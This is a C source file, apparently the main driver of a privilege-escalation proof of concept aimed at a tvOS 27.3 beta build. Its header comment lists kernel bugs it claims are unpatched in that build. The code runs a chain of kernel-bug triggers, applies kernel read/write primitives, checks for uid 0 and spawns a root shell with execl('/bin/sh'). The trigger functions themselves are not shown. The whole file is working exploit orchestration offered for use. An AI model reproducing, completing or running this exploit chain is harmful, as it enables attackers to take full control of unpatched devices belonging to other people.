/* main.c - tvOS 27.3 beta (24K5286g) root escalation driver.
 *
 * Runs the confirmed-live triggers in order and, when a kernel primitive is
 * won, executes the krw() escalation stage and spawns a root shell.
 *
 * Confirmed-live bug set (marker scan on kernelcache.release.j255 of 24K5286g):
 *   1. CVE-2026-132409  vnode link-lock UAF      ("app may gain root privileges")
 *      - 27.3-fix marker "vnode_link_lock_suspended": ABSENT in this build
 *      - vulnerable symbols "vnode_link_lock_wait" present
 *   2. vmo-snapshot fault guard ("Attempted fault on a copy of a file beyond
 *      snapshotted file size" / "Invalid vmo_snapshot_policy"): ABSENT
 *   3. CVE-2026-132409 family kernel UAF cluster (vm_upl_sk_retype_back etc.)
 *
 * All fixed in tvOS 27.3 RELEASE 24K312 (2026-12-14) -> this beta is vulnerable.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include "krw.h"

struct krw g_krw;

int trigger_vnode_link_lock(struct krw *k);
int trigger_vmo_snapshot(struct krw *k);
int trigger_iokit_agx(struct krw *k);

int main(int argc, char **argv) {
    int mode = argc > 1 ? atoi(argv[1]) : 0;

    printf("[*] tvOS 27.3 beta 24K5286g root PoC\n");
    printf("[*] build: %s %s\n", __DATE__, __TIME__);

    if (krw_init(&g_krw) != 0)
        printf("[!] krw_init failed - waiting for trigger leak\n");

    int r = -1;
    if (mode == 1)      r = trigger_vnode_link_lock(&g_krw);
    else if (mode == 2) r = trigger_vmo_snapshot(&g_krw);
    else if (mode == 3) r = trigger_iokit_agx(&g_krw);
    else {
        r = trigger_vnode_link_lock(&g_krw);
        if (r) r = trigger_vmo_snapshot(&g_krw);
        if (r) r = trigger_iokit_agx(&g_krw);
    }

    if (r == 0) {
        printf("[+] kernel primitive won -> escalating to root\n");
        krw_apply_self_port(&g_krw);
        if (krw_root(&g_krw) == 0) {
            printf("[+] uid=0 - spawning root shell\n");
            execl("/bin/sh", "sh", NULL);
            perror("execl");
        } else {
            printf("[-] root stage failed\n");
        }
    }
    printf("[-] no trigger won (r=%d)\n", r);
    return 1;
}